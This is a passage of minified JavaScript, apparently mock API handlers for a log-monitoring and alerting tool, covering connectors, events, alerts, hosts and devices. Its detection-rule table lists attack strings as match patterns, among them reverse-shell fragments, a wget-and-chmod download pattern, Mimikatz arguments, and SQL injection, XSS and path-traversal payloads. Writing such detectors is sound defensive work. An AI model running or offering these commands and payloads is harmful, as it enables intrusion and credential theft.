Date(e-t*jo).toISOString(),n={tenantId:Mo,clientId:`00000000-0000-4000-8000-00000000bbbb`,contentTypes:[`Audit.AzureActiveDirectory`,`Audit.Exchange`],domains:[`example.org`,`example.onmicrosoft.com`],pollSeconds:300};return[{id:`01930f6e-8a4b-7c2d-9e1f-00000000c001`,kind:`m365`,name:`m365-andes`,enabled:!0,settings:n,status:`ok`,lastRunAt:t(2),lastSuccessAt:t(2),nextRunAt:t(-3),failures:0,lastError:null,progress:[{contentType:`Audit.AzureActiveDirectory`,readThrough:t(2)},{contentType:`Audit.Exchange`,readThrough:t(2)}],contentLost:0,eventsStored:18420,createdAt:t(12960),updatedAt:t(12960)},{id:`01930f6e-8a4b-7c2d-9e1f-00000000c002`,kind:`m365`,name:`m365-sucursal`,enabled:!0,settings:{...n,contentTypes:[`Audit.AzureActiveDirectory`],pollSeconds:900},status:`failing`,lastRunAt:t(4),lastSuccessAt:t(4320),nextRunAt:t(-28),failures:6,lastError:{code:`auth_failed`,message:Zr(`token request refused (HTTP 401) invalid_client (AADSTS7000215)`,w.script),at:t(4)},progress:[{contentType:`Audit.AzureActiveDirectory`,readThrough:t(4320)}],contentLost:1,eventsStored:2310,createdAt:t(28800),updatedAt:t(28800)}]}var G=No(),Po=[],Fo=!0;function Io(){return G}function K(e,t,n){return y.json({type:`about:blank`,title:t,status:e,detail:n},{status:e,headers:{"Content-Type":`application/problem+json`}})}var Lo=()=>K(401,`Unauthorized`,`Sign in to continue`),Ro=()=>K(503,`Service Unavailable`,`Connectors are off on this server: set CONNECTOR_SECRET_KEY and restart`),zo=()=>K(409,`Conflict`,`This version of Centinela cannot read this connector as it is stored; remove it and add it again`);async function Bo(e){try{return await e.json()}catch{return}}var Vo=100;function Ho(){return[v.get(`/api/connectors`,()=>j()?y.json({items:[...G].sort((e,t)=>e.name.localeCompare(t.name)).map(e=>Fo?e:{...e,status:`unavailable`}),unreadable:Po,available:Fo}):Lo()),v.post(`/api/connectors`,async({request:e})=>{if(!j())return Lo();let t=St.safeParse(await Bo(e));if(!t.success)return K(400,`Bad Request`,`Invalid body`);if(!Fo)return Ro();if(G.length>=20)return K(409,`Conflict`,`At most 20 connectors; remove one first`);if(G.some(e=>e.name===t.data.name))return K(409,`Conflict`,`A connector with this name exists`);Vo+=1;let n=new Date().toISOString(),r={id:`01930f6e-8a4b-7c2d-9e1f-${Vo.toString(16).padStart(12,`0`)}`,kind:t.data.kind,name:t.data.name,enabled:!0,settings:t.data.settings,status:`waiting`,lastRunAt:null,lastSuccessAt:null,nextRunAt:null,failures:0,lastError:null,progress:t.data.settings.contentTypes.map(e=>({contentType:e,readThrough:null})),contentLost:0,eventsStored:0,createdAt:n,updatedAt:n};return G.push(r),L({actor:M(),action:`connector.create`,target:r.id,details:{kind:r.kind,name:r.name}}),y.json(r,{status:201})}),v.patch(`/api/connectors/:id`,async({params:e,request:t})=>{if(!j())return Lo();let n=_.safeParse(e),r=Pe.safeParse(await Bo(t));if(!n.success||!r.success)return K(400,`Bad Request`,`Invalid body`);if(r.data.credentials!==void 0&&!Fo)return Ro();if(Po.some(e=>e.id===n.data.id))return zo();let i=G.find(e=>e.id===n.data.id);return i?(r.data.enabled!==void 0&&(i.enabled=r.data.enabled),r.data.settings!==void 0&&(i.settings=r.data.settings),i.failures=0,i.nextRunAt=null,i.status=i.enabled?i.lastRunAt===null?`waiting`:i.status:`disabled`,i.updatedAt=new Date().toISOString(),L({actor:M(),action:`connector.update`,target:i.id,details:{name:i.name,...r.data.enabled===void 0?{}:{enabled:r.data.enabled},...r.data.credentials===void 0?{}:{credentials:`replaced`}}}),y.json(i)):K(404,`Not Found`,`Connector not found`)}),v.delete(`/api/connectors/:id`,({params:e})=>{if(!j())return Lo();let t=_.safeParse(e),n=t.success?G.find(e=>e.id===t.data.id)??Po.find(e=>e.id===t.data.id):void 0;return n?(G=G.filter(e=>e!==n),Po=Po.filter(e=>e!==n),L({actor:M(),action:`connector.delete`,target:n.id,details:{kind:n.kind,name:n.name}}),new y(null,{status:204})):K(404,`Not Found`,`Connector not found`)}),v.post(`/api/connectors/:id/test`,({params:e})=>{if(!j())return Lo();if(!Fo)return Ro();let t=_.safeParse(e);if(t.success&&Po.some(e=>e.id===t.data.id))return zo();let n=t.success?G.find(e=>e.id===t.data.id):void 0;if(!n)return K(404,`Not Found`,`Connector not found`);let r=new Date().toISOString(),i=n.lastError?.code===`auth_failed`?{ok:!1,error:{...n.lastError,at:r},subscriptions:[],checkedAt:r}:{ok:!0,error:null,subscriptions:n.settings.contentTypes,checkedAt:r};return y.json(i)})]}var Uo=e=>e.replaceAll(/[\\^$.*+?()[\]{}|/]/g,`\\$&`),Wo=e=>e.map(e=>typeof e==`string`?Uo(e):e.any===`many`?`.*`:`.`).join(``);function Go(e,t){let n={source:e.source,host:e.host,category:e.category,action:e.action,outcome:e.outcome,user:e.user,ip:e.srcIp,port:e.srcPort,message:e.message},r=(Object.hasOwn(n,t)?n[t]:void 0)??e.fields[t];return r==null?void 0:String(r)}function Ko(e){let t=e.split(`.`).map(Number);return t.length===4&&t.every(e=>e>=0&&e<=255)?t.reduce((e,t)=>e*256+t,0):void 0}function qo(e,t){switch(t.kind){case`present`:return!0;case`like`:return RegExp(`^${Wo(t.pattern)}$`,`isu`).test(e);case`compare`:{let n=Number(e);if(Number.isNaN(n))return!1;let{op:r,number:i}=t;return r===`<`?n<i:r===`<=`?n<=i:r===`>`?n>i:n>=i}case`network`:{let[n,r]=[Ko(e),Ko(t.address)];if(n===void 0||r===void 0)return e===t.address;let i=2**(32-t.bits);return Math.floor(n/i)===Math.floor(r/i)}}}function Jo(e,t){switch(e.kind){case`everything`:return!0;case`and`:return e.parts.every(e=>Jo(e,t));case`or`:return e.parts.some(e=>Jo(e,t));case`not`:return!Jo(e.part,t);case`field`:{let n=Go(t,e.field);return n!==void 0&&qo(n,e.test)}case`text`:{let n=RegExp(`(?:^|[^\\p{L}\\p{N}])${Wo(e.pattern)}`,`isu`);return[t.message,t.host,t.user,t.srcIp,...Object.values(t.fields)].some(e=>e!=null&&n.test(String(e)))}}}var Yo=[{id:`centinela-host-silent`,level:`medium`,title:{en:`A host stopped sending events`,es:`Un host dejó de enviar eventos`},description:{en:`Ámbar has received nothing from this host for longer than its limit. The machine may be off or disconnected, or someone may have stopped or reconfigured its log shipper to hide what they do. Check that the host is up and its shipper running; if the silence is expected (a laptop that comes and goes), set the host to have no limit.`,es:`Ámbar no ha recibido nada de este host durante más tiempo que su límite. La máquina puede estar apagada o desconectada, o alguien pudo detener o cambiar su agente de envío de logs para ocultar lo que hace. Revisa que el host esté encendido y su agente funcionando; si el silencio es normal (una laptop que va y viene), quítale el límite al host.`},techniques:[`T1685`],tactics:[`defense-impairment`]},{id:`centinela-archive-stuck`,level:`medium`,title:{en:`The archive of events is not working`,es:`El archivo de eventos no funciona`},description:{en:`For more than an hour Ámbar has not been able to write the days of events that should leave its database, so they stay in it and it grows. If its disk fills, no more events are stored. The disk of the archive may be full or not mounted, or the server may have lost its permissions on the folder. The Events page says which of them it is, and the log of the server says more.`,es:`Desde hace más de una hora Ámbar no puede escribir los días de eventos que deberían salir de su base de datos, así que se quedan ahí y la base crece. Si su disco se llena, ya no se guarda ningún evento. El disco del archivo puede estar lleno o sin montar, o el servidor pudo perder los permisos sobre la carpeta. La página de Eventos dice cuál es el caso, y el registro del servidor dice más.`},techniques:[],tactics:[]}];function Xo(e){return Yo.find(t=>t.id===e)??null}var Zo=6e4,Qo=60,q=(...e)=>({field:null,kind:`contains`,oneOf:e}),$o=(...e)=>({field:`CommandLine`,kind:`contains`,oneOf:e}),es=(...e)=>({field:`CommandLine`,kind:`contains`,allOf:e}),ts=(...e)=>({field:`Image`,kind:`ends`,oneOf:e}),ns=e=>({field:`event.action`,kind:`is`,oneOf:[e]}),rs={field:`cs-method`,kind:`is`,oneOf:[`GET`]},is={"centinela-user-created":{reasons:[ns(`user_created`)]},"centinela-user-added-to-privileged-group":{reasons:[ns(`user_added_to_group`)]},"centinela-sudo-user-not-in-sudoers":{reasons:[ns(`sudo_not_in_sudoers`)]},"centinela-sudo-auth-failure":{reasons:[ns(`sudo_auth_failure`)]},lnx_shell_susp_commands:{reasons:[{field:null,kind:`pattern`,oneOf:[`*wget *; chmod +x*`]}]},lnx_shell_susp_rev_shells:{reasons:[q(`bash -i >& /dev/tcp/`,`nc -e /bin/sh `)]},lnx_privileged_user_creation:{reasons:[q(`new user`),q(`GID=0,`,`UID=0,`,`GID=10,`,`GID=27,`)]},lnx_file_copy:{reasons:[q(`scp `,`rsync `,`sftp `),q(`@`,`:`)]},web_susp_useragents:{reasons:[{field:`cs-user-agent`,kind:`contains`,oneOf:[`Nikto/`,`sqlmap/`,`gobuster/`,`WPScan v`,`Nmap Scripting Engine`,`zgrab/`]}]},web_sql_injection_in_access_logs:{reasons:[rs,{field:null,kind:`pattern`,oneOf:[`select%20*%20`]},q(`select%20version()`,`UNION%20ALL%20SELECT`,`UNION%20SELECT`)],exceptions:!0},web_path_traversal_exploitation_attempt:{reasons:[{field:`cs-uri-query`,kind:`contains`,oneOf:[`../../../etc/`,`..%252f..%252f..%252fetc%252f`]}]},web_jndi_exploit:{reasons:[q(`/Basic/Command/Base64/`,`/Basic/ReverseShell/`)]},web_xss_in_access_logs:{reasons:[rs,q(`=<script>`,`=%3Cscript%3E`,`document.cookie`,` onerror=`)],exceptions:!0},web_win_webshells_in_access_logs:{reasons:[rs,q(`=whoami`,`=net+user`,`=cmd%20/c%`)]},web_ssti_in_access_logs:{reasons:[rs,q(`={{`,`=%7B%7B`,"=${")],exceptions:!0},proc_creation_win_office_spawn_exe_from_users_directory:{reasons:[{field:`ParentImage`,kind:`ends`,oneOf:[`\\WINWORD.EXE`,`\\EXCEL.EXE`]},{field:`Image`,kind:`starts`,oneOf:[`C:\\users\\`]},ts(`.exe`)],exceptions:!0},proc_creation_win_powershell_base64_encoded_cmd:{reasons:[ts(`\\powershell.exe`),$o(` -e`),$o(` JAB`,` SUVYI`,` SQBFAFgA`)],exceptions:!0},proc_creation_win_certutil_download:{reasons:[ts(`\\certutil.exe`),$o(`urlcache `,`verifyctl `),$o(`http`)]},proc_creation_win_mshta_susp_execution:{reasons:[ts(`\\mshta.exe`),$o(`.jpg`,`.png`,`vbscript`,`.zip`)]},proc_creation_win_rundll32_susp_activity:{reasons:[es(`url.dll`,`FileProtocolHandler`)],exceptions:!0},proc_creation_win_hktl_mimikatz_command_line:{reasons:[$o(`mimikatz`),$o(`sekurlsa::`,`privilege::`)]},proc_creation_win_net_user_add:{reasons:[ts(`\\net.exe`,`\\net1.exe`),es(`user`,`add`)]},proc_creation_win_conhost_legacy_option:{reasons:[{field:`IntegrityLevel`,kind:`is`,oneOf:[`High`,`S-1-16-12288`]},es(`conhost.exe`,`0xffffffff`,`-ForceV1`)]}},as={"centinela-ssh-bruteforce":{counts:`event_count`,limits:[{is:`gte`,number:10}],valueField:null,withinMs:5*Zo,same:[`source.ip`,`host.name`],rules:[`centinela-ssh-auth-failure`]},"centinela-ssh-password-spraying":{counts:`value_count`,limits:[{is:`gte`,number:10}],valueField:`user.name`,withinMs:10*Zo,same:[`source.ip`],rules:[`centinela-ssh-auth-failure`]},"centinela-ssh-bruteforce-success":{counts:`temporal_ordered`,limits:[],valueField:null,withinMs:30*Zo,same:[`source.ip`],rules:[`centinela-ssh-bruteforce`,`centinela-ssh-auth-success`]},"centinela-privileged-account-created":{counts:`temporal_ordered`,limits:[],valueField:null,withinMs:10*Zo,same:[`user.name`,`host.name`],rules:[`centinela-user-created`,`centinela-user-added-to-privileged-group`]},"centinela-web-scanning-burst":{counts:`event_count`,limits:[{is:`gte`,number:50}],valueField:null,withinMs:2*Zo,same:[`source.ip`,`host.name`],rules:[`centinela-web-not-found`]}},J=e=>e.toLowerCase(),os=(e,t)=>e===`pattern`?t.split(`*`).filter(e=>e!==``):[t];function ss(e,t){let n=t.map(t=>({start:J(e).indexOf(J(t)),length:t.length})).sort((e,t)=>e.start-t.start),r=[],i=0,a=t=>{let n=i===0?0:Qo;t-i>144?(n>0&&r.push({text:e.slice(i,i+n),hit:!1}),r.push({cut:t-i-n-Qo}),r.push({text:e.slice(t-Qo,t),hit:!1})):t>i&&r.push({text:e.slice(i,t),hit:!1})};for(let{start:t,length:o}of n)t<i||(a(t),r.push({text:e.slice(t,t+o),hit:!0}),i=t+o);let o=e.length-i;return o>84?r.push({text:e.slice(i,i+Qo),hit:!1},{cut:o-Qo}):o>0&&r.push({text:e.slice(i),hit:!1}),r}function cs({field:e,kind:t,oneOf:n,allOf:r},i){let a=e===null?i.message:i.fields[e];if(a==null)return null;let o=String(a),s=e=>t===`ends`?J(o).endsWith(J(e)):t===`starts`?J(o).startsWith(J(e)):t===`is`?J(o)===J(e):os(t,e).every(e=>J(o).includes(J(e))),c=r??n?.filter(s)??[];return c.length===0||!c.every(s)?null:{field:e,from:[],kind:t,wanted:[...c],encoding:null,said:ss(o,c.flatMap(e=>os(t,e)))}}function ls(e,t,n){let r=n.at(-1);if(!r)return null;let i=as[e.name??``];if(i)return{...i,type:`correlation`,percentile:null,silence:!1,same:i.same.map(e=>{let t=r.fields[e];return{field:e,value:t==null?null:String(t)}}),rules:i.rules.flatMap(e=>{let n=t.find(t=>t.name===e);return n?[{id:n.id,title:n.title}]:[]})};let a=e.path.split(`/`).at(-1)?.replace(/\.yml$/,``)??``,o=is[e.name??``]??is[a];if(!o)return null;let s=o.reasons.map(e=>cs(e,r)).filter(e=>e!==null);return s.length===0?null:{type:`sigma`,eventId:r.id,reasons:s,exceptions:o.exceptions??!1}}var us=864e5,ds={"5m":3e5,"1h":36e5,"1d":us};function fs(e){return btoa(e).replace(/\+/g,`-`).replace(/\//g,`_`).replace(/=+$/,``)}function ps(e){try{return atob(e.replace(/-/g,`+`).replace(/_/g,`/`))}catch{return}}function ms(e){let t=e.to?Date.parse(e.to):Date.now();return{from:e.from?Date.parse(e.from):t-us,to:t}}function hs(e,t){let n=Date.parse(e);return n>=t.from&&n<=t.to}function gs(e,t,n,r){let i=0;if(n){let[r=``,a=``]=(ps(n)??``).split(`|`);i=e.findIndex(e=>t(e)<r||t(e)===r&&e.id<a),i===-1&&(i=e.length)}let a=e.slice(i,i+r),o=a[a.length-1];return{items:a,nextCursor:i+r<e.length&&o?fs(`${t(o)}|${o.id}`):null}}var _s=e=>e.toLowerCase();function vs(e,t){let n=ms(t),r=_e(t.q??``);return e.events.filter(e=>hs(e.ts,n)&&(!t.source||e.source===t.source)&&(!t.host||_s(e.host)===_s(t.host))&&(!t.user||e.user===t.user)&&(!t.ip||e.srcIp===t.ip)&&(!t.action||e.action===t.action)&&(!t.outcome||e.outcome===t.outcome)&&(!r.ok||Jo(r.search,e)))}function ys(e,t){return gs(vs(e,t),e=>e.ts,t.cursor,t.limit)}function bs(e,t){let n=vs(e,t);return{events:n.length,complete:!0,fields:t.fields.map(e=>{let r=new Map;for(let t of n){let n=Go(t,e);n!==void 0&&r.set(n,(r.get(n)??0)+1)}let i=[...r].map(([e,t])=>({value:e,events:t}));return i.sort((e,t)=>t.events-e.events||(e.value<t.value?-1:1)),{field:e,events:i.reduce((e,t)=>e+t.events,0),different:i.length,values:i.slice(0,t.limit)}})}}function xs(e,t){let n=vs(e,t),r=Os(n.map(e=>e.ts),ms(t),t);return{events:n.length,overTime:r}}function Ss(e,t){return[e.matchedAt,e.lastSeen].find(e=>hs(e,t))??null}function Cs(e,t){return Ss(e,ms(t))!==null&&(!t.status||t.status.includes(e.status))&&(!t.level||t.level.includes(e.level))&&(!t.ruleId||e.ruleId===t.ruleId)&&(!t.technique||e.techniques.includes(t.technique))&&(!t.host||e.host!==null&&_s(e.host)===_s(t.host))&&(!t.ip||e.entities.ips.includes(t.ip))&&(!t.user||e.entities.users.includes(t.user))}function ws(e,t){let n=ms(t),r=({level:e})=>t.sort===`recent`?``:`${qt(e)} `,i=e=>`${r(e)}${Ss(e,n)??``}`;return gs(e.alerts.filter(e=>Cs(e,t)).toSorted((e,t)=>i(e)<i(t)?1:i(e)>i(t)?-1:0),i,t.cursor,t.limit)}function Ts(e,t){let n=ms(t),r=e.alerts.filter(e=>Cs(e,t)),i=r.map(e=>Ss(e,n)??e.lastSeen);return{alerts:r.length,overTime:Os(i,n,t)}}function Es(e,t){let n=e.alerts.find(e=>e.id===t);if(!n)return;let r=(e.alertEvents.get(t)??[]).map(t=>e.events.find(e=>e.id===t)).filter(e=>e!==void 0).slice(0,100),i=n.ruleType===`system`,a=i?null:e.rules.find(e=>e.id===n.ruleId)??null;return{alert:n,rule:a,monitor:i?Xo(n.ruleId):null,events:r,why:a===null?null:ls(a,e.rules,r),...Va(e,n),threats:Ea(n.entities.ips),inCase:fo(e,n.id)}}function Ds(e,t){let n=t.q?_s(t.q):void 0,r=e.rules.filter(e=>(!n||[e.title,e.name??``,e.description??``,e.id,e.path].some(e=>_s(e).includes(n))||zt(e.id,n))&&(!t.level||t.level.includes(e.level))&&(!t.technique||e.techniques.includes(t.technique))&&(!t.origin||e.origin===t.origin)&&(t.supported===void 0||e.supported===t.supported)&&(t.enabled===void 0||e.enabled===t.enabled)&&(t.waiting===void 0||fa(e)===t.waiting)).map(t=>({...t,matches:e.alerts.filter(e=>e.ruleId===t.id).length,waiting:fa(t)})),i=t.cursor?Number((ps(t.cursor)??``).replace(/^o:/,``)):0,a=Number.isInteger(i)&&i>0?i:0,o=r.slice(a,a+t.limit),s=a+o.length;return{items:o,nextCursor:s<r.length?fs(`o:${s}`):null}}function Os(e,t,n){let r=ds[n.bucket],i=n.utcOffset*6e4,a=new Map;for(let n of e){let e=Date.parse(n);if(e<t.from||e>t.to)continue;let o=Math.floor((e+i)/r)*r-i;a.set(o,(a.get(o)??0)+1)}return[...a.entries()].sort(([e],[t])=>e-t).map(([e,t])=>({t:new Date(e).toISOString(),count:t}))}function ks(e,t=10){let n=new Map;for(let t of e)t!==void 0&&n.set(t,(n.get(t)??0)+1);return[...n.entries()].sort((e,t)=>t[1]-e[1]||e[0].localeCompare(t[0])).slice(0,t)}function As(e,t){let n=ms(t),r=e.events.filter(e=>hs(e.ts,n)),i=e.alerts.filter(e=>Ss(e,n)!==null),o=Object.fromEntries(De.map(e=>[e,i.filter(t=>t.level===e).length])),s=Object.fromEntries(a.map(e=>[e,i.filter(t=>t.status===e).length])),c=new Map(e.rules.map(e=>[e.id,e]));return{events:r.length,alerts:{total:i.length,byLevel:o,byStatus:s},eventsOverTime:Os(r.map(e=>e.ts),n,t),alertsOverTime:Os(i.map(e=>Ss(e,n)??e.lastSeen),n,t),topSourceIps:ks(r.map(e=>e.srcIp)).map(([e,t])=>({ip:e,count:t})),topUsers:ks(r.map(e=>e.user)).map(([e,t])=>({user:e,count:t})),topRules:ks(i.map(e=>e.ruleId)).map(([e,t])=>{let n=c.get(e);return{ruleId:e,title:n?.title??e,level:n?.level??`informational`,count:t}})}}function js(e,t){let n=ms(t),r=new Map,i=new Map;for(let t of e.rules)if(t.supported&&t.enabled)for(let e of t.techniques)r.set(e,(r.get(e)??0)+1),fa(t)&&i.set(e,(i.get(e)??0)+1);let a=new Map;for(let t of e.alerts)if(Ss(t,n)!==null)for(let e of t.techniques)a.set(e,(a.get(e)??0)+1);let o=e=>({id:e.id,name:e.name,url:e.url,rules:r.get(e.id)??0,waiting:i.get(e.id)??0,alerts:a.get(e.id)??0});return{tactics:e.attack.tactics.map(t=>{let n=e.attack.techniques.filter(e=>e.tactics.includes(t.shortname)),i=n.filter(e=>!e.subtechnique).sort((e,t)=>e.name.localeCompare(t.name)).flatMap(e=>[o(e),...n.filter(t=>t.subtechnique&&t.id.startsWith(`${e.id}.`)).filter(e=>r.has(e.id)||a.has(e.id)).sort((e,t)=>e.id.localeCompare(t.id)).map(o)]);return{id:t.id,shortname:t.shortname,name:t.name,techniques:i}})}}var Ms=36e5,Ns=e=>`01930f6e-8a4b-7c2d-9e1f-5ea4c${e.toString(16).padStart(7,`0`)}`,Ps=[{id:Ns(1),name:`Failed sign-ins`,q:`action:ssh_login outcome:failure`,createdBy:k,createdAt:new Date(Date.now()-50*Ms).toISOString()},{id:Ns(2),name:`Web errors without the health check`,q:`sc-status>=500 not "GET /health"`,createdBy:k,createdAt:new Date(Date.now()-3*Ms).toISOString()}],Fs=10;function Is(e){let t=_e(e??``);if(t.ok)return;let{code:n,position:r}=t.error;return T(400,`Bad Request`,`Invalid query`,[{path:`q`,message:`${ue[n]} (character ${r+1})`}])}function Ls(e){let t=(t,n,r)=>v.get(t,({request:t})=>{let i=n.safeParse(D(t));return i.success?Is(i.data.q)??r(e(),i.data):E(i.error)});return[t(`/api/events`,pe,(e,t)=>y.json(ys(e,t))),t(`/api/events/values`,at,(e,t)=>y.json(bs(e,t))),t(`/api/events/histogram`,st,(e,t)=>y.json(xs(e,t))),t(`/api/events/export`,ge,(e,t)=>{let{items:n}=ys(e,{...t,limit:200});return new y(n.map(e=>`${JSON.stringify(e)}\n`).join(``),{headers:{"Content-Type":`application/x-ndjson; charset=utf-8`,"Content-Disposition":`attachment; filename="events.ndjson"`}})}),v.get(`/api/events/:id`,({params:t})=>{let n=_.safeParse(t);if(!n.success)return E(n.error);let r=e().events.find(e=>e.id===n.data.id);return r?y.json(r):T(404,`Not Found`,`No such event.`)}),v.get(`/api/searches`,()=>y.json({items:[...Ps].sort((e,t)=>e.name.toLowerCase()<t.name.toLowerCase()?-1:1)})),v.post(`/api/searches`,async({request:e})=>{let t=Rt.safeParse(await O(e));if(!t.success)return E(t.error);let n=Is(t.data.q);if(n)return n;let{name:r,q:i}=t.data;if(Ps.some(e=>e.name.toLowerCase()===r.toLowerCase()))return T(409,`Conflict`,`A saved search with this name exists`);Fs+=1;let a={id:Ns(Fs),name:r,q:i,createdBy:M(),createdAt:new Date().toISOString()};return Ps=[...Ps,a],L({actor:M(),action:`search.save`,target:a.id,details:{name:r,q:i}}),y.json(a,{status:201})}),v.delete(`/api/searches/:id`,({params:e})=>{let t=_.safeParse(e);if(!t.success)return E(t.error);let n=Ps.find(({id:e})=>e===t.data.id);return n?(Ps=Ps.filter(({id:e})=>e!==n.id),L({actor:M(),action:`search.delete`,target:n.id,details:{name:n.name,q:n.q}}),new y(null,{status:204})):T(404,`Not Found`,`Saved search not found`)})]}var Rs=6e4;function zs(e){return{sources:[],firstSeenAt:null,lastSeenAt:null,lastEventAt:null,lagSeconds:null,eventsLast24h:0,linesRejected:0,lastRejectedAt:null,silentAfterSeconds:Pt,note:null,declared:!1,status:`ok`,...e}}function Bs(e=Date.now()){let t=t=>new Date(e-t*Rs).toISOString();return[zs({name:`bastion-01`,sources:[`linux_auth`],firstSeenAt:t(12960),lastSeenAt:t(1),lastEventAt:t(1.05),lagSeconds:3,eventsLast24h:1210,linesRejected:41,lastRejectedAt:t(35)}),zs({name:Mr,sources:[`linux_auth`],firstSeenAt:t(43200),lastSeenAt:t(Nr),lastEventAt:t(Nr+1),lagSeconds:60,declared:!0,note:Zr(`Standby database`,w.script),status:`silent`}),zs({name:`laptop-07`,sources:[`windows_event`],firstSeenAt:t(28800),lastSeenAt:t(4320),lastEventAt:t(4322),lagSeconds:120,silentAfterSeconds:null,declared:!0,note:`Comes and goes`}),zs({name:`new-host-01`,declared:!0,status:`waiting`}),zs({name:`web-01`,sources:[`linux_auth`,`nginx_access`],firstSeenAt:t(12960),lastSeenAt:t(2),lastEventAt:t(2.2),lagSeconds:12,eventsLast24h:8450,silentAfterSeconds:3600,declared:!0}),zs({name:`WS-0187`,sources:[`windows_event`],firstSeenAt:t(8640),lastSeenAt:t(6),lastEventAt:t(6.5),lagSeconds:30,eventsLast24h:412,linesRejected:3,lastRejectedAt:t(7200)})]}function Vs(e=Date.now()){let t=t=>new Date(e-t*Rs).toISOString(),n=(e,...n)=>n.map(n=>({at:t(e),text:n,cut:!1}));return{"bastion-01":[{source:`linux_auth`,reason:`not a syslog line`,lines:41,firstAt:t(4320),lastAt:t(35),samples:[...n(4320,`Traceback (most recent call last):`,`  File "/usr/local/bin/keys-sync", line 88, in <module>`,`    main()`),...n(35,`    raise ConnectionError(err, request=request)`,``),...n(35,Zr(`requests.exceptions.ConnectionError:`,w.script))]}],"WS-0187":[{source:`windows_event`,reason:`not a Windows event (EventID missing or invalid)`,lines:3,firstAt:t(7202),lastAt:t(7200),samples:[...n(7202,`{"Channel":"Security","Computer":"WS-0187","Message":""}`),...n(7200,`{"Channel":"System","Computer":"WS-0187"}`),{at:t(7200),text:`{"Channel":"Application","Computer":"WS-0187","Message":"${`0`.repeat(900)}`,cut:!0}]}]}}var Y=Bs(),Hs=Vs(),Us=null,X=[],Ws={on:!0,working:!0,port:514,refused:[]};function Gs(e,t=0){let{name:n,kind:r}=e,i={...e,createdAt:new Date().toISOString(),createdBy:M()};X.push(i);let a=Y.find(e=>e.name===n);if(a||(a=zs({name:n,declared:!0,status:`waiting`}),Y.push(a)),t>0){let e=new Date().toISOString();Object.assign(a,{status:`ok`,sources:[r===`fortigate`||r===`mikrotik`?r:`syslog`],firstSeenAt:e,lastSeenAt:e,lastEventAt:e,eventsLast24h:t})}return i}function Ks(){return Y}function Z(e,t,n){return y.json({type:`about:blank`,title:t,status:e,detail:n},{status:e,headers:{"Content-Type":`application/problem+json`}})}function qs(e){return y.json({type:`about:blank`,title:`Conflict`,status:409,detail:`Another device has it`,errors:[{path:e,message:`is taken`}]},{status:409,headers:{"Content-Type":`application/problem+json`}})}async function Js(e){try{return await e.json()}catch{return}}function Ys(e){return[`# What ${e.host.name} sends, and the key with which it does: only administrators should read it.`,`pipeline:`,`  outputs:`,...e.token.sources.map(t=>[`    - name: http`,`      uri: "/api/ingest?source=${t}&host=${e.host.name}&ack=stored"`,`      header: "Authorization Bearer ${e.secret}"`].join(`
`)),``].join(`
`)}function Xs(){return[v.get(`/api/hosts`,()=>j()?y.json({items:[...Y].sort((e,t)=>e.name.localeCompare(t.name))}):Z(401,`Unauthorized`,`Sign in to continue`)),v.get(`/api/hosts/:name/unread`,({params:e})=>j()?y.json({items:Hs[String(e.name)]??[]}):Z(401,`Unauthorized`,`Sign in to continue`)),v.patch(`/api/hosts/:name`,async({params:e,request:t})=>{if(!j())return Z(401,`Unauthorized`,`Sign in to continue`);let n=it.safeParse(e.name),r=de.safeParse(await Js(t));if(!n.success||!r.success)return Z(400,`Bad Request`,`Invalid body`);let i=Y.find(e=>e.name===n.data);return i?(r.data.silentAfterSeconds!==void 0&&(i.silentAfterSeconds=r.data.silentAfterSeconds),r.data.note!==void 0&&(i.note=r.data.note),i.declared=!0,L({actor:M(),action:`host.update`,target:i.name,details:{...r.data}}),y.json(i)):Z(404,`Not Found`,`Host not found`)}),v.delete(`/api/hosts/:name`,({params:e})=>{if(!j())return Z(401,`Unauthorized`,`Sign in to continue`);let t=Y.findIndex(({name:t})=>t===e.name),[n]=Y.slice(t,t+1);return t===-1||!n?Z(404,`Not Found`,`Host not found`):n.lastSeenAt===null?(Y.splice(t,1),X=X.filter(e=>e.name!==n.name),ta(`host ${n.name}`.slice(0,100)),L({actor:M(),action:`host.delete`,target:n.name,details:{}}),new y(null,{status:204})):Z(409,`Conflict`,`It has sent something, so it stays`)}),v.post(`/api/hosts`,async({request:e})=>{if(!j())return Z(401,`Unauthorized`,`Sign in to continue`);let t=he.safeParse(await Js(e));if(!t.success)return Z(400,`Bad Request`,`Invalid body`);let{name:n,system:r,sources:i,again:a}=t.data;a&&ta(`host ${n}`.slice(0,100));let o=Y.find(e=>e.name===n);o||(o=zs({name:n,declared:!0,status:`waiting`}),Y.push(o));let{token:s,secret:c}=ea({label:`host ${n}`.slice(0,100),sources:i,hosts:[n.replace(/[A-Z]+/g,e=>e.toLowerCase())]});L({actor:M(),action:`host.create`,target:n,details:{system:r,sources:i,token:s.id}});let l={host:o,token:s,secret:c},u={...l,config:{filename:`fluent-bit.yaml`,text:Ys(l)},authority:Us};return y.json(u,{status:201})}),v.get(`/api/devices`,()=>{if(!j())return Z(401,`Unauthorized`,`Sign in to continue`);let e={items:X.toSorted((e,t)=>e.name.localeCompare(t.name)),collector:{...Ws,lastSeenAt:Ws.working?new Date(Date.now()-4e3).toISOString():null,refused:Ws.refused.filter(({address:e})=>!X.some(t=>t.address===e))}};return y.json(e)}),v.post(`/api/devices`,async({request:e})=>{if(!j())return Z(401,`Unauthorized`,`Sign in to continue`);let t=Ze.safeParse(await Js(e));if(!t.success)return Z(400,`Bad Request`,`Invalid body`);let{name:n,address:r,kind:i,timezone:a}=t.data;if(X.some(e=>e.name.toLowerCase()===n.toLowerCase()))return qs(`name`);if(X.some(e=>e.address===r))return qs(`address`);let o=Gs(t.data);return L({actor:M(),action:`device.create`,target:n,details:{address:r,kind:i,timezone:a}}),y.json(o,{status:201})}),v.patch(`/api/devices/:name`,async({params:e,request:t})=>{if(!j())return Z(401,`Unauthorized`,`Sign in to continue`);let n=jt.safeParse(await Js(t));if(!n.success)return Z(400,`Bad Request`,`Invalid body`);let r=X.find(({name:t})=>t===e.name);if(!r)return Z(404,`Not Found`,`Device not found`);let{address:i,kind:a,timezone:o}=n.data;if(X.some(e=>e!==r&&e.address===i))return qs(`address`);let s={...r,address:i??r.address,kind:a??r.kind,timezone:o??r.timezone};return X=X.map(e=>e===r?s:e),L({actor:M(),action:`device.update`,target:r.name,details:{...n.data}}),y.json(s)}),v.delete(`/api/devices/:name`,({params:e})=>{if(!j())return Z(401,`Unauthorized`,`Sign in to continue`);let t=X.find(({name:t})=>t===e.name);if(!t)return Z(404,`Not Found`,`Device not found`);X=X.filter(e=>e!==t);let n=Y.find(({name:e})=>e===t.name);return 